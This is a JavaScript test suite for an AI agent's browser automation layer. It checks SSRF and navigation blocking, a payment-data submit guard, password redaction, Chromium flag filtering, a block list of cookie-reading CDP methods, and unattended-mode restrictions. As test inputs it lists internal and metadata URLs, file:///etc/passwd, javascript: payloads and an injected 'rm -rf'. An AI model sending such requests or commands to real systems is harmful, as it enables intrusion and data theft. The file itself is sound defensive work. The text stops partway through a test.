import assert from "node:assert/strict";
import http from "node:http";
import { mkdtemp, readFile, rm, stat, symlink, writeFile } from "node:fs/promises";
import { existsSync, lstatSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { describe, it } from "node:test";
import { CdpPipeClient } from "../desktop/browser/cdp-pipe.mjs";
import {
  isPrivateOrReservedIp,
  parseAllowedUrl,
  assertSafeNavigationUrl,
  installNavigationGuard,
} from "../desktop/browser/policy.mjs";
import { buildCompactAxState, readFormControlMetadata } from "../desktop/browser/ax.mjs";
import {
  isBlockedCdpMethod,
  validateBatchSteps,
  NativeBrowserEngine,
} from "../desktop/browser/native-engine.mjs";
import { BrowserRouter } from "../desktop/browser/router.mjs";
import {
  buildChromiumArgs,
  parseExtraChromiumArgs,
  validateExtraChromiumArgs,
  buildChromiumEnv,
  cleanupStaleSingletonLocks,
  findChromiumExecutable,
  getPersistentProfileDir,
  resolveDisplayMode,
} from "../desktop/browser/chromium.mjs";
import { isDeniedByTurn } from "../desktop/tool-policy.mjs";

describe("CdpPipeClient (NUL-delimited pipe transport)", () => {
  it("frames requests/responses across split chunks and filters events by sessionId", async () => {
    const toBrowser = new PassThrough();
    const fromBrowser = new PassThrough();
    const client = new CdpPipeClient(toBrowser, fromBrowser);

    const written = [];
    toBrowser.on("data", (chunk) => {
      written.push(chunk);
      const raw = Buffer.concat(written).toString("utf8");
      if (raw.includes("\0")) {
        const msg = JSON.parse(raw.split("\0")[0]);
        // Deliver response split across two chunks to test buffering.
        const payload = JSON.stringify({ id: msg.id, result: { ok: true, echo: msg.method } }) + "\0";
        fromBrowser.write(payload.slice(0, 12));
        fromBrowser.write(payload.slice(12));
      }
    });

    const eventsS1 = [];
    const eventsAll = [];
    client.onEvent((method, p) => { if (method === "Page.loadEventFired") eventsS1.push(p); }, { sessionId: "S1" });
    client.onEvent((method, p) => { if (method === "Page.loadEventFired") eventsAll.push(p); });

    const res = await client.send("Runtime.evaluate", { expression: "1+1" }, { sessionId: "S1" });
    assert.deepEqual(res, { ok: true, echo: "Runtime.evaluate" });

    fromBrowser.write(JSON.stringify({ method: "Page.loadEventFired", sessionId: "S1", params: { ts: 1 } }) + "\0");
    fromBrowser.write(JSON.stringify({ method: "Page.loadEventFired", sessionId: "S2", params: { ts: 2 } }) + "\0");
    assert.equal(eventsS1.length, 1);
    assert.equal(eventsS1[0].ts, 1);
    assert.equal(eventsAll.length, 2);

    client.close();
  });

  it("rejects when aborted via AbortSignal", async () => {
    const toBrowser = new PassThrough();
    const fromBrowser = new PassThrough();
    const client = new CdpPipeClient(toBrowser, fromBrowser);
    const ac = new AbortController();
    const pending = client.send("Page.navigate", { url: "https://example.com" }, { signal: ac.signal, timeoutMs: 10_000 });
    ac.abort();
    await assert.rejects(pending, /stopped|aborted/i);
    client.close();
  });

  it("enforces max inbound buffer cap without OOM", () => {
    const toBrowser = new PassThrough();
    const fromBrowser = new PassThrough();
    const client = new CdpPipeClient(toBrowser, fromBrowser, { maxBufferBytes: 64 });
    let closed = false;
    client.onClose(() => {
      closed = true;
    });
    fromBrowser.write("a".repeat(128));
    assert.equal(closed, true);
  });
});

describe("Native browser navigation & SSRF policy", () => {
  it("detects private, loopback, link-local, metadata, and IPv4-mapped IPv6 addresses", () => {
    for (const ip of [
      "127.0.0.1",
      "10.0.0.5",
      "172.16.1.1",
      "192.168.1.25",
      "169.254.169.254",
      "100.64.0.1",
      "0.0.0.0",
      "::1",
      "fc00::1",
      "fe80::1",
      "::ffff:127.0.0.1",
      "::ffff:169.254.169.254",
      "::ffff:7f00:1",
      "::ffff:a9fe:a9fe",
    ]) {
      assert.equal(isPrivateOrReservedIp(ip), true, `expected ${ip} to be private/reserved`);
    }
    for (const ip of ["93.184.216.34", "1.1.1.1", "2606:2800:220:1:248:1893:25c8:1946"]) {
      assert.equal(isPrivateOrReservedIp(ip), false, `expected ${ip} to be public`);
    }
  });

  it("blocks non-http schemes, localhost, internal TLDs, and numeric/octal IPs", () => {
    for (const bad of [
      "file:///etc/passwd",
      "chrome://settings",
      "chrome-extension://abc/index.html",
      "javascript:alert(1)",
      "data:text/html,<h1>hi</h1>",
      "http://localhost:3000",
      "http://foo.localhost/",
      "http://printer.local/",
      "http://metadata.google.internal/",
      "http://127.0.0.1:8080",
      "http://169.254.169.254/latest/meta-data/",
      "http://2130706433/",
      "http://0x7f000001/",
      "http://[::1]:8000/",
      "http://[::ffff:127.0.0.1]/",
    ]) {
      assert.throws(() => parseAllowedUrl(bad), `expected ${bad} to be rejected`);
    }
    const ok = parseAllowedUrl("https://example.com/path?a=1");
    assert.equal(ok.hostname, "example.com");
  });

  it("blocks DNS rebinding / hostnames resolving to private IPs", async () => {
    const fakeLookup = async (host) => {
      if (host === "rebind.example.com") return [{ address: "10.0.0.42", family: 4 }];
      if (host === "public.example.com") return [{ address: "93.184.216.34", family: 4 }];
      throw new Error("ENOTFOUND");
    };
    await assert.rejects(
      assertSafeNavigationUrl("https://rebind.example.com/secret", { lookup: fakeLookup }),
      /private or reserved/i,
    );
    const ok = await assertSafeNavigationUrl("https://public.example.com/", { lookup: fakeLookup });
    assert.equal(ok, "https://public.example.com/");
  });

  it("fails CDP Fetch.requestPaused on redirect to private IP and continues safe requests", async () => {
    const calls = [];
    let eventHandler = null;
    const fakeCdp = {
      send: async (method, params) => {
        calls.push({ method, params });
        return {};
      },
      onEvent: (fn) => {
        eventHandler = fn;
        return () => {};
      },
    };
    const blocked = [];
    const lookup = async (h) =>
      h === "good.example.com" ? [{ address: "93.184.216.34", family: 4 }] : [{ address: "127.0.0.1", family: 4 }];

    await installNavigationGuard(fakeCdp, "S1", { lookup, onBlocked: (b) => blocked.push(b) });
    assert.equal(calls[0].method, "Fetch.enable");

    const tick = () => new Promise((r) => setTimeout(r, 15));
    eventHandler("Fetch.requestPaused", { requestId: "r1", resourceType: "Document", request: { url: "https://good.example.com/" } });
    await tick();
    assert.equal(calls.at(-1).method, "Fetch.continueRequest");

    eventHandler("Fetch.requestPaused", { requestId: "r2", resourceType: "Document", request: { url: "http://169.254.169.254/latest/meta-data" } });
    await tick();
    assert.equal(calls.at(-1).method, "Fetch.failRequest");
    assert.equal(blocked.length, 1);

    eventHandler("Fetch.requestPaused", { requestId: "r3", resourceType: "Document", request: { url: "https://evil.example.com/ssrf" } });
    await tick();
    assert.equal(calls.at(-1).method, "Fetch.failRequest");
    assert.equal(blocked.length, 2);
  });
});

describe("Submit guard payment processor origins", () => {
  it("lets card data reach the named processor API and nowhere else", async () => {
    const calls = [];
    let handler;
    const cdp = { send: async (method, params) => { calls.push({ method, params }); return {}; }, onEvent: fn => { handler = fn; return () => {}; } };
    const guard = await installNavigationGuard(cdp, "S1", { lookup: async () => [{ address: "93.184.216.34", family: 4 }] });
    const armed = guard.armSubmitGuard({ expectedOrigin: "https://js.stripe.com", secrets: ["4242424242424242"],
      cardFillOnly: true, processorOrigins: ["https://api.stripe.com"] });
    const post = async (requestId, url, postData) => {
      handler("Fetch.requestPaused", { requestId, resourceType: "XHR", request: { url, method: "POST", postData } });
      await new Promise(r => setTimeout(r, 15));
      return calls.find(c => c.params?.requestId === requestId).method;
    };
    assert.equal(await post("a", "https://api.stripe.com/v1/payment_methods", "card[number]=4242424242424242"), "Fetch.continueRequest");
    assert.equal(await post("b", "https://stats.example.com/beacon", "page=checkout"), "Fetch.failRequest");
    assert.equal(armed.blocked, null);
    for (const [id, url] of [["c", "https://api.stripe.com.example.com/x"], ["d", "http://api.stripe.com/x"]]) {
      assert.equal(await post(id, url, "n=4242424242424242"), "Fetch.failRequest");
    }
    assert.ok(armed.blocked);
    guard();
  });
});

describe("Compact AX snapshot & diffing", () => {
  it("assigns [eN] refs to interactive nodes and marks newly-appeared elements with *", () => {
    const nodes1 = [
      { nodeId: "1", role: { value: "RootWebArea" }, name: { value: "Home" }, backendDOMNodeId: 10 },
      { nodeId: "2", role: { value: "textbox" }, name: { value: "Email" }, value: { value: "a@b.com" }, backendDOMNodeId: 11 },
      { nodeId: "3", role: { value: "button" }, name: { value: "Continue" }, backendDOMNodeId: 12 },
      { nodeId: "4", role: { value: "generic" }, name: { value: "" }, ignored: true, backendDOMNodeId: 13 },
    ];
    const snap1 = buildCompactAxState(nodes1);
    assert.equal(snap1.elements.length, 2);
    assert.equal(snap1.refMap.get("e1")?.backendNodeId, 11);
    assert.equal(snap1.refMap.get("e2")?.backendNodeId, 12);
    const text1 = snap1.compactLines.join("\n");
    assert.match(text1, /\[e1\] textbox "Email" \(value="a@b\.com"\)/);
    assert.doesNotMatch(text1, /^\*/m);

    const nodes2 = [
      ...nodes1,
      { nodeId: "5", role: { value: "button" }, name: { value: "Confirm order" }, backendDOMNodeId: 14 },
    ];
    const snap2 = buildCompactAxState(nodes2, { prevRefKeys: snap1.refKeys });
    assert.equal(snap2.elements.length, 3);
    const text2 = snap2.compactLines.join("\n");
    assert.match(text2, /\*\[e3\] button "Confirm order"/);
    assert.doesNotMatch(text2, /\*\[e1\]/);
  });

  it("emits form field metadata and strictly redacts password input values", () => {
    const nodes = [
      { nodeId: "1", role: { value: "RootWebArea" }, name: { value: "Sign In" }, backendDOMNodeId: 10 },
      { nodeId: "2", role: { value: "textbox" }, name: { value: "Email" }, value: { value: "colt@example.com" }, backendDOMNodeId: 11 },
      { nodeId: "3", role: { value: "textbox" }, name: { value: "Password" }, value: { value: "SuperSecret123!" }, backendDOMNodeId: 12 },
      { nodeId: "4", role: { value: "textbox" }, name: { value: "Empty Pass" }, value: { value: "" }, backendDOMNodeId: 13 },
    ];
    const domMeta = new Map([
      [11, { id: "login-email", inputName: "email", inputType: "email", autocomplete: "username", fieldKey: "username" }],
      [12, { id: "login-pass", inputName: "password", inputType: "password", autocomplete: "current-password", fieldKey: "password", isPassword: true, hasValue: true }],
      [13, { id: "confirm-pass", inputName: "confirm_password", inputType: "password", autocomplete: "new-password", fieldKey: "password", isPassword: true, hasValue: false }],
    ]);

    const snap = buildCompactAxState(nodes, { domMeta });
    const emailEl = snap.elements.find((e) => e.name === "Email");
    assert.equal(emailEl.id, "login-email");
    assert.equal(emailEl.inputName, "email");
    assert.equal(emailEl.inputType, "email");
    assert.equal(emailEl.autocomplete, "username");
    assert.equal(emailEl.fieldKey, "email");
    assert.equal(emailEl.value, "colt@example.com");

    const passEl = snap.elements.find((e) => e.name === "Password");
    assert.equal(passEl.id, "login-pass");
    assert.equal(passEl.inputName, "password");
    assert.equal(passEl.inputType, "password");
    assert.equal(passEl.autocomplete, "current-password");
    assert.equal(passEl.fieldKey, "password");
    assert.equal(passEl.hasValue, true);
    assert.equal("value" in passEl, false);

    const emptyPassEl = snap.elements.find((e) => e.name === "Empty Pass");
    assert.equal(emptyPassEl.hasValue, undefined);
    assert.equal("value" in emptyPassEl, false);

    const joined = snap.compactLines.join("\n");
    assert.equal(joined.includes("SuperSecret123!"), false);
    assert.match(joined, /\[e2\] textbox "Password" \(type=password, field=password, hasValue=true\)/);
  });
});

describe("Chromium persistent profile, stale lock cleanup, and display-aware args", () => {
  it("creates persistent profile dir with 0700 mode and seeds Preferences without overwriting existing ones", async () => {
    const dataDir = await mkdtemp(path.join(os.tmpdir(), "botkins-prof-"));
    try {
      const profileDir = getPersistentProfileDir(dataDir);
      assert.equal(profileDir, path.join(dataDir, "browser-profile", "default"));
      if (process.platform !== "win32") {
        const st = await stat(profileDir);
        assert.equal(st.mode & 0o777, 0o700);
      }
      const prefsPath = path.join(profileDir, "Default", "Preferences");
      const seeded = JSON.parse(await readFile(prefsPath, "utf8"));
      assert.equal(seeded.credentials_enable_service, false);
      assert.equal(seeded.profile.password_manager_enabled, false);
      assert.equal(seeded.autofill.profile_enabled, false);
      assert.equal(seeded.autofill.credit_card_enabled, false);

      // Existing Preferences file must not be overwritten on subsequent launches.
      seeded.custom_marker = "keep-me";
      await writeFile(prefsPath, JSON.stringify(seeded));
      getPersistentProfileDir(dataDir);
      const after = JSON.parse(await readFile(prefsPath, "utf8"));
      assert.equal(after.custom_marker, "keep-me");
    } finally {
      await rm(dataDir, { recursive: true, force: true });
    }
  });

  it("cleans stale SingletonLock/Cookie/Socket when recorded PID is dead, and preserves locks for a live PID", async () => {
    const dir = await mkdtemp(path.join(os.tmpdir(), "botkins-lock-"));
    try {
      const lockPath = path.join(dir, "SingletonLock");
      const cookiePath = path.join(dir, "SingletonCookie");
      const socketPath = path.join(dir, "SingletonSocket");

      // Dead PID (999999999 is far above typical max PIDs).
      await symlink("testhost-999999999", lockPath);
      await writeFile(cookiePath, "12345");
      await writeFile(socketPath, "");
      const deadRes = cleanupStaleSingletonLocks(dir, { isPidAlive: () => false });
      assert.equal(deadRes.cleaned, true);
      assert.equal(deadRes.pid, 999999999);
      assert.equal(existsSync(lockPath), false);
      assert.equal(existsSync(cookiePath), false);
      assert.equal(existsSync(socketPath), false);

      // Live PID (current process) must never be removed.
      await symlink(`testhost-${process.pid}`, lockPath);
      await writeFile(cookiePath, "67890");
      const liveRes = cleanupStaleSingletonLocks(dir, { isPidAlive: () => true });
      assert.equal(liveRes.cleaned, false);
      assert.equal(liveRes.pid, process.pid);
      assert.ok(lstatSync(lockPath).isSymbolicLink());
      assert.equal(existsSync(cookiePath), true);
    } finally {
      await rm(dir, { recursive: true, force: true });
    }
  });

  it("turns off AutomationControlled so Google sign-in works, and merges safe extra flags (#736)", () => {
    const base = buildChromiumArgs({ profileDir: "/tmp/p", displayMode: "headless", platform: "linux", env: {} });
    assert.ok(base.includes("--disable-blink-features=AutomationControlled"));
    assert.equal(base.at(-1), "about:blank");

    const merged = buildChromiumArgs({
      profileDir: "/tmp/p",
      displayMode: "headless",
      platform: "linux",
      env: { BOTKINS_CHROMIUM_ARGS: "--lang=en-US --remote-debugging-port=9222" },
      userArgs: "--disable-blink-features=Foo --force-device-scale-factor=1 --no-sandbox",
      extraArgs: ["--ignore-certificate-errors"],
    });
    assert.deepEqual(merged.filter((a) => a.startsWith("--disable-blink-features")), ["--disable-blink-features=AutomationControlled,Foo"]);
    assert.ok(merged.includes("--lang=en-US"));
    assert.ok(merged.includes("--force-device-scale-factor=1"));
    assert.equal(merged.includes("--remote-debugging-port=9222"), false);
    assert.equal(merged.includes("--no-sandbox"), false);
    assert.ok(merged.includes("--ignore-certificate-errors"), "code-supplied extraArgs stay trusted");

    assert.deepEqual(parseExtraChromiumArgs("  --lang=en-US  rm -rf  ").args, ["--lang=en-US"]);
    assert.equal(parseExtraChromiumArgs("--user-data-dir=/x").rejected.length, 1);
    assert.equal(validateExtraChromiumArgs(" --lang=en-US "), "--lang=en-US");
    assert.throws(() => validateExtraChromiumArgs("--load-extension=/x"), /not allowed/);
    assert.throws(() => validateExtraChromiumArgs("x".repeat(3000)), /characters/);
  });

  it("resolves visible vs headless display modes and builds appropriate launch args and env", () => {
    // Linux + valid X11 DISPLAY + auto -> visible
    const linuxX11 = resolveDisplayMode({ displayMode: "auto", platform: "linux", env: { DISPLAY: ":103" } });
    assert.deepEqual(linuxX11, { mode: "auto", visible: true, headless: false });

    const visibleArgs = buildChromiumArgs({
      profileDir: "/tmp/p",
      displayMode: "auto",
      platform: "linux",
      env: { DISPLAY: ":103" },
    });
    assert.equal(visibleArgs.includes("--headless=new"), false);
    assert.equal(visibleArgs.includes("--incognito"), false);
    assert.equal(visibleArgs.includes("--password-store=basic"), true);
    assert.equal(visibleArgs.includes("--window-size=1280,900"), true);
    assert.equal(visibleArgs.includes("--window-position=0,0"), true);

    // Linux without DISPLAY + auto -> headless
    const linuxNoX11 = resolveDisplayMode({ displayMode: "auto", platform: "linux", env: {} });
    assert.deepEqual(linuxNoX11, { mode: "auto", visible: false, headless: true });

    const headlessArgs = buildChromiumArgs({
      profileDir: "/tmp/p",
      displayMode: "auto",
      platform: "linux",
      env: {},
    });
    assert.equal(headlessArgs.includes("--headless=new"), true);
    assert.equal(headlessArgs.includes("--password-store=basic"), true);
    assert.equal(headlessArgs.includes("--window-position=0,0"), false);

    // macOS/Windows auto -> headless; explicit visible -> visible
    assert.equal(resolveDisplayMode({ displayMode: "auto", platform: "darwin", env: { DISPLAY: ":0" } }).visible, false);
    assert.equal(resolveDisplayMode({ displayMode: "visible", platform: "darwin", env: {} }).visible, true);
    assert.equal(resolveDisplayMode({ displayMode: "headless", platform: "linux", env: { DISPLAY: ":103" } }).visible, false);

    // Env forwarding keeps X11 variables and drops unrelated secrets
    const childEnv = buildChromiumEnv({
      platform: "linux",
      env: {
        PATH: "/usr/bin",
        HOME: "/home/test",
        DISPLAY: ":103",
        XAUTHORITY: "/tmp/.Xauth",
        XDG_RUNTIME_DIR: "/run/user/1000",
        DBUS_SESSION_BUS_ADDRESS: "unix:path=/run/user/1000/bus",
        LANG: "en_US.UTF-8",
        OPENAI_API_KEY: "sk-secret-do-not-leak",
      },
    });
    assert.equal(childEnv.DISPLAY, ":103");
    assert.equal(childEnv.XAUTHORITY, "/tmp/.Xauth");
    assert.equal(childEnv.XDG_RUNTIME_DIR, "/run/user/1000");
    assert.equal(childEnv.DBUS_SESSION_BUS_ADDRESS, "unix:path=/run/user/1000/bus");
    assert.equal(childEnv.LANG, "en_US.UTF-8");
    assert.equal(childEnv.OPENAI_API_KEY, undefined);
  });
});

describe("Batch step validation & CDP method blocklist", () => {
  it("accepts closed typed actions and rejects eval/cdp/oversized batches", () => {
    const steps = validateBatchSteps([
      { action: "type", ref: "e1", text: "hello" },
      { action: "click", ref: "e2" },
      { action: "wait", ms: 200 },
    ]);
    assert.equal(steps.length, 3);

    assert.throws(() => validateBatchSteps([]), /non-empty/i);
    assert.throws(() => validateBatchSteps([{ action: "eval", expression: "1" }]), /disallowed/i);
    assert.throws(() => validateBatchSteps([{ action: "cdp", method: "Page.navigate" }]), /disallowed/i);
    assert.throws(() => validateBatchSteps([{ action: "fill", fields: [{ selector: "#name", text: "a", submit: true }] }]), /Invalid arguments/);
    assert.throws(() => validateBatchSteps([{ action: "fill", fields: Array.from({ length: 15 }, () => ({ selector: "#name", text: "x" })) }, { action: "click", ref: "e2" }]), /at most 15/i);
    assert.throws(() => validateBatchSteps([{ action: "verify", checked: false }]), /needs a ref or selector/);
    assert.throws(
      () => validateBatchSteps(Array.from({ length: 16 }, () => ({ action: "wait", ms: 10 }))),
      /at most 15/i,
    );
  });

  it("blocks dangerous CDP domains and methods", () => {
    for (const m of [
      "Browser.setDownloadBehavior",
      "Fetch.enable",
      "Network.getCookies",
      "Network.getAllCookies",
      "Storage.getCookies",
      "Target.createTarget",
      "SystemInfo.getInfo",
    ]) {
      assert.equal(isBlockedCdpMethod(m), true, `expected ${m} to be blocked`);
    }
    assert.equal(isBlockedCdpMethod("DOM.getDocument"), false);
    assert.equal(isBlockedCdpMethod("Page.getLayoutMetrics"), false);
  });
});

describe("BrowserRouter (extension-first, native fallback, trust & vault isolation)", () => {
  function makeStubExtension(connected = true) {
    const calls = [];
    const ext = {
      connected: () => connected,
      devices: () => (connected ? [{ id: "ext-1", name: "Chrome", kind: "extension" }] : []),
      tools: () =>
        connected
          ? [
              { name: "browser_list" },
              { name: "browser_open" },
              { name: "browser_click" },
              { name: "browser_type" },
              { name: "browser_batch" },
              { name: "browser_eval" },
              { name: "browser_cdp" },
            ]
          : [],
      call: async (name, input) => {
        calls.push({ name, input });
        if (name === "browser_tabs") return { tabs: [{ id: 42, active: true, url: "https://example.com" }] };
        if (name === "browser_batch") return { tabId: input.tabId, ok: true, completedSteps: input.steps.length, verified: true };
        if (name === "browser_click" && input.ref === "bad") throw new Error("not found");
        return { ok: true, via: "extension", name, input, tabId: input.tabId ?? 42 };
      },
      secureFill: async (deviceId, args) => ({ ok: true, deviceId, args }),
    };
    return { ext, calls };
  }

  function makeStubNative() {
    const calls = [];
    const native = {
      id: "native",
      name: "Built-in Chromium",
      call: async (name, input, ctx) => {
        calls.push({ name, input, ctx });
        return { ok: true, via: "native", name, input };
      },
      status: () => ({
        id: "native",
        name: "Built-in Chromium",
        kind: "native",
        available: true,
        running: false,
        tabs: 0,
        visible: true,
        persistent: true,
        displayMode: "auto",
      }),
    };
    return { native, calls };
  }

  it("returns visible, persistent, default, and supportsCredentialFill metadata in browser_list", async () => {
    const { ext: extOn } = makeStubExtension(true);
    const { native } = makeStubNative();
    const routerBoth = new BrowserRouter({ extension: extOn, nativeEngine: native, nativeEnabled: () => true });
    const listBoth = await routerBoth.call("browser_list", {});
    assert.equal(listBoth.browsers.length, 2);
    const extEntry = listBoth.browsers.find((b) => b.kind === "extension");
    const natEntry = listBoth.browsers.find((b) => b.kind === "native");
    assert.equal(extEntry.default, true);
    assert.equal(extEntry.visible, true);
    assert.equal(extEntry.persistent, true);
    assert.equal(extEntry.supportsCredentialFill, true);
    assert.equal(natEntry.default, false);
    assert.equal(natEntry.visible, true);
    assert.equal(natEntry.persistent, true);
    assert.equal(natEntry.supportsCredentialFill, true);

    const { ext: extOff } = makeStubExtension(false);
    const routerNativeOnly = new BrowserRouter({ extension: extOff, nativeEngine: native, nativeEnabled: () => true });
    const listNativeOnly = await routerNativeOnly.call("browser_list", {});
    assert.equal(listNativeOnly.browsers.length, 1);
    assert.equal(listNativeOnly.browsers[0].kind, "native");
    assert.equal(listNativeOnly.browsers[0].default, true);
  });

  it("supports snapshot: true pass-through on browser_open and browser_navigate for extension", async () => {
    const { ext, calls } = makeStubExtension(true);
    const { native } = makeStubNative();
    const router = new BrowserRouter({ extension: ext, nativeEngine: native, nativeEnabled: () => false });

    const opened = await router.call("browser_open", { url: "https://example.com", snapshot: true, maxChars: 2000 });
    assert.equal(opened.via, "extension");
    assert.equal(opened.snapshot.name, "browser_snapshot");
    assert.equal(calls.length, 2);
    assert.equal(calls[0].input.snapshot, undefined);
    assert.equal(calls[1].name, "browser_snapshot");
    assert.equal(calls[1].input.maxChars, 2000);
  });

  it("defaults to paired extension even when nativeBrowser is enabled, and routes explicit browser:'native' to native", async () => {
    const { ext, calls: extCalls } = makeStubExtension(true);
    const { native, calls: nativeCalls } = makeStubNative();
    const router = new BrowserRouter({
      extension: ext,
      nativeEngine: native,
      nativeEnabled: () => true,
    });

    const r1 = await router.call("browser_open", { url: "https://example.com" });
    assert.equal(r1.via, "extension");
    assert.equal(extCalls.length, 1);

    const r2 = await router.call("browser_open", { browser: "native", url: "https://example.com" });
    assert.equal(r2.via, "native");
    assert.equal(nativeCalls.length, 1);
  });

  it("falls back to native when no extension is connected and nativeBrowser is enabled", async () => {
    const { ext } = makeStubExtension(false);
    const { native } = makeStubNative();
    const router = new BrowserRouter({ extension: ext, nativeEngine: native, nativeEnabled: () => true });

    assert.ok(router.tools().length > 0);
    const res = await router.call("browser_open", { url: "https://example.com" });
    assert.equal(res.via, "native");
  });

  it("exposes native to devices() and secureFill() for interactive owner while keeping unattended/member and payments isolated", async () => {
    const { ext } = makeStubExtension(false);
    const { native } = makeStubNative();
    let secureFillPayload = null;
    native.secureFill = async (payload) => {
      secureFillPayload = payload;
      return { ok: true, filled: ["password"], missing: [] };
    };
    const router = new BrowserRouter({ extension: ext, nativeEngine: native, nativeEnabled: () => true });

    const ownerDevices = router.devices();
    assert.equal(ownerDevices.length, 1);
    assert.equal(ownerDevices[0].id, "native");
    assert.equal(ownerDevices[0].kind, "native");
    assert.equal(ownerDevices[0].supportsCredentialFill, true);

    // Interactive owner-only: excluded for unattended and member turns.
    assert.deepEqual(router.devices({ unattended: true }), []);
    assert.deepEqual(router.devices({ member: true }), []);

    const fillRes = await router.secureFill("native", { tabId: 1, origin: "https://example.com", fields: [] });
    assert.equal(fillRes.ok, true);
    assert.equal(secureFillPayload.origin, "https://example.com");

    await assert.rejects(
      router.secureFill("native", { tabId: 1, origin: "https://example.com" }, { unattended: true }),
      /only available in interactive owner chats/i,
    );
    await assert.rejects(
      router.secureFill("native", { tabId: 1, origin: "https://example.com" }, { member: true }),
      /restricted to the host owner/i,
    );

    // A pre-checkout native engine cannot silently fall back to a paired tab.
    await assert.rejects(
      router.paymentInspect("native", { tabId: 1, origin: "https://example.com" }),
      /Chromium extension/i,
    );
    await assert.rejects(
      router.paymentLptFill("native", { tabId: 1, origin: "https://example.com" }),
      /Chromium extension/i,
    );
    await assert.rejects(
      router.paymentCardFill("native", { tabId: 1, origin: "https://example.com" }),
      /Chromium extension/i,
    );
  });

  it("blocks native browser, browser_eval, and browser_cdp in unattended turns and blocks all browser tools in member chats", async () => {
    const { ext } = makeStubExtension(true);
    const { native } = makeStubNative();
    const router = new BrowserRouter({ extension: ext, nativeEngine: native, nativeEnabled: () => true });

    assert.deepEqual(router.tools({ member: true }), []);
    await assert.rejects(
      router.call("browser_open", { url: "https://example.com" }, { member: true }),
      /restricted to the host owner/i,
    );

    const unattendedNames = router.tools({ unattended: true }).map((t) => t.name);
    assert.equal(unattendedNames.includes("browser_eval"), false);
    assert.equal(unattendedNames.includes("browser_cdp"), false);

    await assert.rejects(
      router.call("browser_open", { browser: "native", url: "https://example.com" }, { unattended: true }),
      /only available in interactive owner chats/i,
    );
    await assert.rejects(
      router.call("browser_eval", { expression: "1" }, { unattended: true }),
      /only available in interactive owner chats/i,
    );
  });

  it("executes browser_batch sequentially against extension and stops on first failure", async () => {
    const { ext, calls } = makeStubExtension(true);
    const { native } = makeStubNative();
    const router = new BrowserRouter({ extension: ext, nativeEngine: native, nativeEnabled: () => false });

    const out = await router.call("browser_batch", {
      steps: [
        { action: "type", ref: "e1", text: "hi" },
        { action: "click", ref: "bad" },
        { action: "click", ref: "e3" },
      ],
    });
    assert.equal(out.ok, false);
    assert.equal(out.completedSteps, 1);
    assert.equal(out.results.length, 2);
    assert.deepEqual(calls.map(c => c.name), ["browser_tabs", "browser_type", "browser_tabs", "browser_click"]);
    assert.equal(calls[3].input.tabId, 42);
    await assert.rejects(router.call("browser_batch", { steps: [{ action: "click", ref: "e1" }], verify: [{ text: "Done" }] }), /Update the extension/);
    assert.equal(calls.length, 4, "legacy verification is refused before any write");
  });

  it("pins the negotiated browser and tab per chat and never falls back on disconnect", async () => {
    const { ext, calls } = makeStubExtension();
    const devices = [{ id: "old" }, { id: "new", batchV1: true }];
    ext.devices = () => devices;
    const router = new BrowserRouter({ extension: ext });
    const chat = { botId: "a", chatId: "c" };
    await router.call("browser_open", { browser: "new", url: "https://example.com" }, chat);
    await router.call("browser_batch", { steps: [{ action: "wait", ms: 10 }], verify: [{ text: "Done" }] }, chat);
    assert.equal(calls.length, 2);
    assert.equal(calls[1].name, "browser_batch");
    assert.equal(calls[1].input.browser, "new");
    assert.equal(calls[1].input.tabId, 42);
    await router.call("browser_snapshot", {}, { ...chat, chatId: "other" });
    assert.equal(calls[2].input.browser, "old");
    assert.equal(calls[2].input.tabId, undefined);
    devices.pop();
    await assert.rejects(router.call("browser_click", { ref: "e1" }, chat), /offline/);
    assert.equal(calls.length, 3);
  });

  it("rejects a failed wait or unverified reply and keeps snapshot deltas local to the pinned tab", async () => {
    const { ext } = makeStubExtension();
    ext.devices = () => [{ id: "new", batchV1: true }];
    const router = new BrowserRouter({ extension: ext });
    const context = { chatId: "test" };
    let elements = [{ ref: "e1", name: "A" }, { ref: "e2", name: "B" }];
    ext.call = async (name, { tabId = 4 }) => name === "browser_snapshot"
      ? { tabId, elements, text: "constant", url: "https://example.com" }
      : { tabId, matched: false, ok: true, completedSteps: 1 };
    await assert.rejects(router.call("browser_wait", { text: "Ready" }), /did not match/);
    await assert.rejects(router.call("browser_batch", { steps: [{ action: "wait", ms: 10 }], verify: [{ text: "Ready" }] }), /Unconfirmed/);
    await router.call("browser_snapshot", {}, context);
    elements = [elements[0], { ref: "e3", name: "C" }];
    const delta = await router.call("browser_snapshot", { delta: true }, context);
    assert.deepEqual(delta.removedRefs, ["e2"]);
    assert.deepEqual(delta.elements, [elements[1]]);
    assert.equal(delta.text, "");
    assert.equal((await router.call("browser_snapshot", { tabId: 7, delta: true }, context)).delta, undefined);
  });
});

describe("Tool policy browser guardrails", () => {
  it("denies browser_eval and browser_cdp in unattended runs and denies browser family on panel refreshes", () => {
    const bot = { id: "bot-1" };
    const chat = { id: "chat-1", personId: "owner" };
    const routineRun = { scheduleId: "r-1" };
    const panelRun = { panelId: "p-1" };

    assert.equal(isDeniedByTurn({}, bot, chat, routineRun, null, "browser_eval", "browser"), true);
    assert.equal(isDeniedByTurn({}, bot, chat, routineRun, null, "browser_cdp", "browser"), true);
    assert.equal(isDeniedByTurn({}, bot, chat, routineRun, null, "browser_open", "browser"), false);

    assert.equal(isDeniedByTurn({}, bot, chat, panelRun, null, "browser_open", "browser"), true);
    assert.equal(isDeniedByTurn({}, bot, chat, panelRun, null, "browser_snapshot", "browser"), true);

    assert.equal(isDeniedByTurn({}, bot, chat, null, null, "browser_open", "browser"), false);
    assert.equal(isDeniedByTurn({}, bot, chat, null, null, "browser_eval", "browser"), false);
  });
});

describe("NativeBrowserEngine live Chromium pipe smoke test", () => {
  const exe = findChromiumExecutable();
  it("launches headless Chromium over --remote-debugging-pipe and enforces SSRF block by default", { skip: !exe }, async () => {
    const engine = new NativeBrowserEngine({
      executable: exe,
      allowPrivate: false,
      idleMs: 60_000,
    });
    try {
      await assert.rejects(
        engine.call("browser_open", { url: "http://127.0.0.1:1/" }),
        /private or reserved/i,
      );
      const list = await engine.call("browser_tabs", {});
      assert.ok(Array.isArray(list.tabs));
      assert.equal(engine.status().running, true);
      assert.equal(engine.status().transport, "pipe");
    } finally {
      await engine.close();
      assert.equal(engine.status().running, false);
    }
  });

  it("drives a real page end-to-end (open, snapshot + * diff, batch type/select/click, screenshot)", { skip: !exe }, async () => {
    const tmpDir = await mkdtemp(path.join(os.tmpdir(), "botkins-nb-test-"));
    const html = `<!doctype html>
      <html><head><title>Botkins Browser Test</title></head><body>
        <h1>Checkout Form</h1>
